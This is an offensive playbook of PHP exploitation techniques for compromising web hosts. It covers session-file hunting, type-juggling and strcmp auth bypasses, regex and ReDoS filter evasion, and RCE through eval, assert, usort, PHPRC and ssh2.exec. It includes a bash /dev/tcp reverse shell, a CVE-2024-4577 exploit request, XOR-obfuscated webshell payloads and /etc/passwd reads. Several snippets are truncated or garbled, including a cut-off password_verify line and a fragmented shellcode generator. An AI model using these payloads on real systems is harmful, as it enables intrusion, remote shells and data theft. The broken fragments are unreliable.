# PHP Tricks — Field Playbook

## Session & Cookie Locations

**When to use:** Hunting for stolen/leaked session artifacts on a compromised host or shared filesystem; targeting phpMyAdmin session reuse.

| Item | Value |
|---|---|
| Cookie names | `PHPSESSID`, `phpMyAdmin` |
| Session dirs | `/var/lib/php/sessions`, `/var/lib/php5/`, `/tmp/` |
| Session file naming | `sess_<id>` |

1. List session files and note ownership/age.

```bash
ls -la /var/lib/php/sessions/ /var/lib/php5/ /tmp/sess_* 2>/dev/null
```

2. Reuse a captured cookie value as the filename stem to locate the on-disk session.

```bash
find / -name 'sess_d1d531db62523df80e1153ada1d4b02e' 2>/dev/null
```

3. Read the session file to recover serialized state (CSRF tokens, role flags).

```bash
cat /tmp/sess_d1d531db62523df80e1153ada1d4b02e
```

---

## Loose Comparison / Type Juggling

**When to use:** Source review shows `==`, `!=`, `in_array()` without strict flag, or numeric/hash comparisons against user input.

**Version matrix (decisive for every case below):**

| Behavior | PHP ≤7.x | PHP 8.0+ |
|---|---|---|
| `"string" == 0` | true | false (non-numeric string) |
| `"X" == 0` | true | false |
| Numeric-string coercion | yes | yes |
| Hex-string numeric handling | version-dependent across legacy releases | reworked |
| `strcmp()` array → null | warning, returns null | `TypeError` |
| `assert()` string eval | works | removed in 8.0 |

1. Test numeric-zero-string equality: any hash of the form `0e` + digits compares `==` to another numeric-zero string.

```
"0e3264578" == "0e1234567"   // true
```

2. Generate matching candidates yourself instead of relying on precomputed tables.

```bash
python3 -c "
import re,string
for _ in range(2000000):
    h=''.join(random.choice(string.hexdigits.lower()) for _ in range(32))
    if re.fullmatch(r'0e[0-9]+',h): print(h); break
"
```

3. Check whether the app used `in_array()` without the strict flag.

```php
$values = array("apple","orange","pear","grape");
var_dump(in_array(0, $values));       // True
var_dump(in_array(0, $values, true));  // False
```

4. Send `0` / `0e...` / `true` / `null` as the compared parameter and observe which value flips the branch.

5. Legacy `strcmp()`/`strcasecmp()` bypass (PHP < 8 only): submit an array parameter so the function returns `null` and loose surrounding logic treats it as equality.

```
password[]=
```

```php
if (!strcmp("real_pwd","real_pwd")) { echo "Real Password"; } else { echo "No Real Password"; }
// Real Password
if (!strcmp(array(),"real_pwd")) { echo "Real Password"; } else { echo "No Real Password"; }
// Real Password
```

6. Same legacy pattern with `strcasecmp()`.

7. Strict-mode but pre-cast comparison: `(int) "1abc" === (int) "1xyz"` is `true` — look for casts applied to both sides before `===`.

---

## preg_match() Blacklist Bypasses

**When to use:** Input is filtered by a regex (`preg_match`, blacklist checks) before reaching a sink.

### Newline bypass (no `s` modifier)

**When to use:** Pattern anchored with `^` and built on `.*`, and the app only inspects the first line.

1. Confirm the pattern's anchoring and modifiers.
2. Send the payload with a newline (`%0A` in URL-encoded form, or a multi-line JSON body) so the anchored pattern fails to reach the blacklisted token on line 2.

```
"cmd": "cat /etc/passwd"
```

```php
$myinput="aaaaaaa
11111111";
echo preg_match("/1/",$myinput);        // 1
echo preg_match("/1.*$/",$myinput);     // 1
echo preg_match("/^.*1/",$myinput);     // 0
echo preg_match("/^.*1.*$/",$myinput);  // 0
```

### PCRE error-return bypass (large input)

**When to use:** Target is legacy (tested on PHP 5.2.5; not reproduced on 7.3.15) and the app equates `false` (error) with `0` (no match).

1. Confirm `pcre.backtrack_limit` and error handling semantics.
2. Send an oversized field so PCRE aborts.

```
payload = '{"cmd": "ls -la", "injected": "'+ "a"*1000001 + '"}'
```

### ReDoS → `false` → bypass

**When to use:** The filter regex is backtracking-heavy and the app treats a `false` return as "clean". PHP's `pcre.backtrack_limit` defaults to 1,000,000 (the `preg_*` recursion limit of 100,000 is the older PCRE `pcre.recursion_limit`).

1. Measure the backtracking limit.

```bash
php -i | grep -i 'pcre.backtrack_limit\|pcre.recursion_limit'
```

2. Send a payload that forces ~1,000,000 backtracking steps (500k forward + 500k backward) so `preg_match()` returns `false` and the payload tail is processed by the sink.

```
payload = f"@dimariasimone on{'X'*500_001} {{system('id')}}"
```

3. For SSTI targets, swap the tail to a template expression; for command sinks, swap to the desired command.

---

## Type Juggling for PHP Obfuscation

**When to use:** Building a numeric or string filter-evasion payload that must remain numerically comparable.

```php
$obfs = "1"; //string "1"
$obfs++; //int 2
$obfs += 0.2; //float 2.2
$obfs = 1 + "7 IGNORE"; //int 8
$obfs = "string" + array("1.1 striiing")[0]; //float 1.1
$obfs = 3+2 * (TRUE + TRUE); //int 7
$obfs .= ""; //string "7"
$obfs += ""; //int 7
```

---

## Execute After Redirect (EAR)

**When to use:** The app sets `header("Location: ...")` without `die`/`exit`; the body then still contains sensitive data.

1. Confirm the response body after the redirect header.
2. Do not follow redirects; inspect the raw body of the 30x response.

```bash
curl -s -i 'http://target/app?action=redirect' | head -40
```

---

## register_argc_argv / CLI-Disguise Bypass

**When to use:** The app branches on `empty($_SERVER['argv'])` to detect CLI vs web mode.

**Precondition:** `register_argc_argv = On` (default on many CLI setups; off ⇒ `$_SERVER['argv']` is null in web requests and the trick fails).

1. Confirm the setting.

```bash
php -i | grep -i register_argc_argv
```

2. Send space-separated query params so they populate `$_SERVER['argv']` like CLI arguments.

```
?--configPath=/lalala
```

3. Confirm the app now takes the CLI code path (e.g. it parses and uses the injected argument).

---

## password_hash / password_verify Weaknesses

**When to use:** Reviewing auth code that uses bcrypt via `password_hash`/`PASSWORD_BCRYPT`/`PASSWORD_DEFAULT`.

**Precondition:** bcrypt algorithm. Bcrypt truncates the password at 72 bytes.

1. Confirm hashing algorithm from the stored hash prefix (`$2y$` = bcrypt).
2. Confirm the 72-byte truncation behavior: two passwords sharing the same first 72 bytes verify against the same hash.

```php
$cont=71; echo password_verify(str_repeat("a",$cont), password_hash(str_repeat("a",$cont)."b", PASSW
False

$cont=72; echo password_verify(str_repeat("a",$cont), password_hash(str_repeat("a",$cont)."b", PASSW
True
```

---

## HTTP Header Bypass via PHP Error / Input-Count Limits

**When to use:** The app sets security headers (CSP, X-Frame-Options) after code that can be made to emit large output.

**Precondition:** PHP skips response headers once input limits are exceeded — observed with >1,000 GET/POST parameters or >20 uploaded files under the tested configuration. Confirm the app prints errors/echoes user input before the `header()` call.

1. Baseline the response headers.

```bash
curl -s -D- -o /dev/null 'http://target/'
```

2. Flood the request with >1,000 parameters.

```bash
python3 -c "
print('GET /?%s HTTP/1.1' % '&'.join('a%d=1'%i for i in range(1200)))
" > req.txt
```

3. Or upload >20 files.
4. Re-check that the CSP/other headers are now missing from the response.

---

## ssh2.exec Stream Wrapper RCE

**When to use:** The `ssh2` PHP extension is installed and user input is concatenated into `fopen()`/`file_get_contents()` targets.

**Preconditions:** `ssh2.so` present under `/etc/php*/mods-available/`, visible via `php -m`, or an FTP-reachable `php8.1_conf/` directory. Requires a working SSH credential on the target host.

1. Confirm the extension.

```bash
ls /etc/php*/mods-available/ | grep -i ssh2
php -m | grep -i ssh2
```

2. Confirm the vulnerable sink pattern (wrapper prefix taken from user input).

```php
$wrapper = strpos($_GET['format'], '://') !== false ? $_GET['format'] : '';
$file_content = fopen($wrapper ? $wrapper . $file : $file, 'r');
```

3. Confirm blind execution by watching egress.

```bash
tcpdump -ni tun0 icmp
```

4. Execute a command over local SSH; the trailing `#` comments out the server-appended suffix.

```
GET /download.php?id=54&show=true&format=ssh2.exec://yuri:mustang@127.0.0.1:22/ping%2010.10.14.6%20-c%201#
```

5. Upgrade to a reverse shell once validated.

```
format=ssh2.exec://yuri:mustang@127.0.0.1:22/bash%20-c%20'bash%20-i%20>&%20/dev/tcp/10.10.14.6/443%200>&1'#
```

6. Note the connection originates from the target, inheriting the injected account's privileges.

---

## Code Execution Sinks

**When to use:** Confirming command execution from source review or a working injection point.

| Function | Result |
|---|---|
| `system("ls");` | RCE, prints output |
| `` `ls`; `` | RCE, prints output |
| `shell_exec("ls");` | RCE, output in return value |

**Static-analysis sink list to grep for:**

```
exec, shell_exec, system, passthru, eval, popen
unserialize, include, file_put_contents
$_COOKIE | if # Track attacker-controlled sources into conditional or dangerous sinks
```

---

## RCE via preg_replace() `/e` (PHP 5 only)

**When to use:** Legacy PHP 5 runtime where `/e` is still accepted.

**Precondition:** `PREG_REPLACE_EVAL` — deprecated in PHP 5.5, **removed in PHP 7.0**.

```
preg_replace(pattern,replace,base)
preg_replace("/a/e","phpinfo()","whatever")
```

The pattern must match at least once for the replacement to be evaluated.

---

## RCE via eval()

**When to use:** User input reaches an `eval()`/`create_function` string.

```
'.system('uname -a'); $dummy='
'.system('uname -a');#
'.system('uname -a');//
'.phpinfo().'
```

---

## RCE via assert()

**When to use:** User input is embedded inside an assertion string.

**Precondition:** string assertions evaluated as code — deprecated in PHP 7.2, **removed in PHP 8.0**.

1. Break the surrounding syntax, inject the payload, repair the syntax using `and`, `&&` (`%26%26`), or `|`. Do **not** use `or`, `||`, or `;` — the payload would not execute.

```
?page=a','NeVeR') === false and system('ls') and strpos('a
```

2. Alternative: append file disclosure to the same string.

```
'.highlight_file('.passwd').'
```

3. If source is available, corrupt a variable instead of the syntax.

```
$file = "hola"
```

---

## RCE via usort()

**When to use:** User input reaches `usort()`'s callback argument.

1. Close the callback, inject code, comment out the remainder.

```
VALUE: );phpinfo();#
```

```
VALUE: );}[PHP CODE];#
```

2. Calibrate the number of closing parentheses by observing error messages.

| Probe | Observed | Meaning |
|---|---|---|
| `?order=id;}//` | `Parse error: syntax error, unexpected ';'` | missing closing paren(s) |
| `?order=id);}//` | warning | correct arity |
| `?order=id));}//` | `Parse error: syntax error, unexpected ')'` | too many closing brackets |

---

## RCE via .htaccess

**When to use:** You can upload files into a directory where Apache `AllowOverride` permits `.htaccess` directives.

1. Upload an `.htaccess` remapping an attacker-chosen extension to the PHP handler.
2. Upload the code file under that extension.
3. Request it.

---

## RCE via Environment Variables

**When to use:** You can set PHP env vars (e.g. via a separate env-injection bug) and can upload files.

### PHPRC → custom php.ini → auto_prepend_file

**Precondition:** ability to set `PHPRC` and to upload files.

1. Upload `shellcode.php` containing the payload.
2. Upload `evil.ini` containing the `auto_prepend_file` directive pointing at `shellcode.php`.
3. Set `PHPRC` to the path of `evil.ini`.

### PHPRC → /dev/fd/0 (FreeBSD, no file upload)

**Precondition:** FreeBSD target; request body is delivered on stdin; `allow_url_include` if using the `data://` variant.

```bash
curl "http://10.12.72.1/?PHPRC=/dev/fd/0" --data-binary 'auto_prepend_file="/etc/passwd"'
```

```bash
curl "http://10.12.72.1/?PHPRC=/dev/fd/0" --data-binary $'allow_url_include=1\nauto_prepend_file="data://text/plain;base64,PD8KICAgcGhwaW5mbygpOwo/Pg=="'
```

### LD_PRELOAD

Set `LD_PRELOAD` to load an arbitrary shared library when other binaries execute — may or may not take effect depending on the SAPI/child process.

---

## Persistent auto_prepend_file via On-Disk PHP Config

**When to use:** You have write access to an active PHP configuration file (e.g. Plesk / SAP config trees) and want persistence.

**Preconditions:** write access to a loaded `php.ini`; the edit affects only SAPIs that read that file.

| SAPI | Config read |
|---|---|
| Server module (mod_php) | at startup only (restart required) |
| CGI | per invocation |
| CLI | per invocation |

1. Edit the active `php.ini` and add the directive.

```ini
auto_prepend_file="/path/to/shellcode.php"
```

2. For server-module PHP, restart the service so the config is re-read.

```bash
sudo systemctl restart apache2
```

---

## XAMPP CGI RCE — CVE-2024-4577

**When to use:** Windows CGI deployment of `php-cgi.exe` (XAMPP) where the server constructs CGI arguments from the request.

1. Confirm the target is a vulnerable Windows CGI/XAMPP php-cgi build.
2. Send the option-injection request; the exploit substitutes byte `0xAD` for `-` before later normalization.

```
POST /test.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input HTTP/1.1
Host: {{host}}
User-Agent: curl/8.3.0
Accept: */*
Content-Length: 23
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive
```

3. Put the PHP payload in the request body (it is loaded via `php://input`).

---

## Sanitization Bypass via Brainfuck / Char-Constructed Calls

**When to use:** The app allows a restricted character set but you can call methods/functions dynamically.

1. Call a function by name built from `chr()`.

```
(1)->{system($_GET[chr(97)])}
```

2. Multi-line JSON to defeat line-based filters.

```json
{
"cmd": "cat /etc/passwd"
}
```

---

## Xdebug Unauthenticated RCE

**When to use:** `phpinfo()` exposes Xdebug; remote debugging is enabled and reachable.

1. Confirm Xdebug in `phpinfo()` output and note `xdebug.mode` and `xdebug.client_host`/`client_port`.
2. If `xdebug.mode=debug` and the client port is reachable, use an Xdebug exploit implementation (nqxcode/xdebug-exploit).

---

## Variable Variables

**When to use:** Source review shows `$$x`, `${...}` dynamic variable names fed by user input.

```php
$x = 'Da';
$$x = 'Drums';

echo $x; //Da
echo $$x; //Drums
echo $Da; //Drums
echo "${Da}"; //Drums
echo "$x ${$x}"; //Da Drums
echo "$x ${Da}"; //Da Drums
```

---

## RCE via Arbitrary Object Creation: `new $_GET["a"]($_GET["b"])`

**When to use:** The app instantiates a class name supplied by the user.

1. Identify a class in the codebase (or a vendor library) with a dangerous `__construct`/`__destruct`/`__toString` chain that reaches a magic method such as `__call`/`__invoke` on an attacker-controlled argument.
2. Pass the class name and the argument.

```
/index.php?a=EvilClass&b=id
```

---

## Letterless / Numberless PHP Execution

**When to use:** A WAF blocks alphabetic or numeric characters in the executed PHP code (not in the parameter values).

### Octal

```
$_="\163\171\163\164\145\155(\143\141\164\40\56\160\141\163\163\167\144)"; #system(cat .passwd);
```

### XOR

```
$_=("%28"^"[").("%33"^"[").("%34"^"[").("%2c"^"[").("%04"^"[").("%28"^"[").("%34"^"[").("%2e"^"[").("%29"^"[").("%38"^"[").("%3e"^"["); #show_source
$__=("%0f"^"!").("%2f"^"_").("%3e"^"_").("%2c"^"_").("%2c"^"_").("%28"^"_").("%3b"^"_"); #.passwd
$___=$__; #Could be not needed inside eval
$_($___); #If ¢___ not needed then $_($__), show_source(.passwd)
```

### XOR easy shellcode (function/arg from `$_GET`)

```
$_="`{{{"^"?<>/"; // $_ = '_GET';
${$_}[_](${$_}[__]); // $_GET[_]($_GET[__]);

$_="`{{{"^"?<>/";${$_}[_](${$_}[__]); // $_ = '_GET'; $_GET[_]($_GET[__]);
```

3. Deliver it.

```
POST: /action.php?_=system&__=cat+flag.php
Content-Type: application/x-www-form-urlencoded

comando=$_="`{{{"^"?<>/";${$_}[_](${$_}[__]);
```

### XOR shellcode generator (inside eval)

```bash
#!/bin/bash

if [[ -z $1 ]]; then
echo "USAGE: $0 CMD"
exit
fi

CMD=$1
CODE="\$_='\
```

```
lt;>/'^'{{{{';\${\$_}[_](\${\$_}[__]);" `$_='
```

```
lt;>/'^'{{{{'; --> _GET` `${$_}[_](${$_}[__]); --> $_GET[_]($_GET[__])` `So, the function is inside $_GET[_] and the parameter is inside $_GET[__]` http --form POST "http://victim.com/index.php?_=system&__=$CMD" "input=$CODE"
```

---

## SSRF in PHP Functions

**When to use:** User input reaches `fopen()`, `file_get_contents()`, `curl_*`, `gethostbyname()`, `fsockopen()`, `get_headers()`, or `preg_*` with a URL.

1. Enumerate reachable sink functions.
2. Use PHP stream wrappers to reach internal services (`http://`, `gopher://`, `dict://`, `file://`, `php://filter`).
3. Confirm egress and blind callbacks.

---

## Debugging & Error Disclosure

**When to use:** You need PHP error messages to reach a sink during authorized testing.

**Precondition:** write access to the effective `php.ini` (e.g. `/etc/php5/apache2/php.ini`); restart rights.

1. Set `display_errors = On` in the applicable `php.ini`.
2. Restart the web server.

```bash
sudo systemctl restart apache2
```

3. Do not leave this enabled in production — error output may disclose secrets.

---

## Deobfuscating PHP Code

**When to use:** Recovering logic from an obfuscated sample.

1. Use an online deobfuscator (e.g. unphp.net) for a quick pass.
2. Local alternative: run the sample through a formatter/beautifier, then grep for sinks.

```bash
php -r '$c=file_get_contents("sample.php");' 
```

---

## PHP Wrappers & Protocols

**When to use:** Application-level read/write restrictions block direct file access, but wrapper-prefixed targets are accepted.

| Wrapper | Use |
|---|---|
| `php://filter` | read a file with encoding transforms (base64 to defeat content filters) |
| `data://` | inline code/data (needs `allow_url_include=1`) |
| `expect://` | command execution (needs `allow_url_include=1`) |
| `file://` | local file read |
| `php://input` | request body as a stream |
| `phar://` | object deserialization via phar metadata |

**Precondition for `data://`, `expect://`, `php://input` as `auto_prepend_file`/`include` targets:** `allow_url_include=On`.

Example base64 read:

```
php://filter/convert.base64-encode/resource=/etc/passwd
```
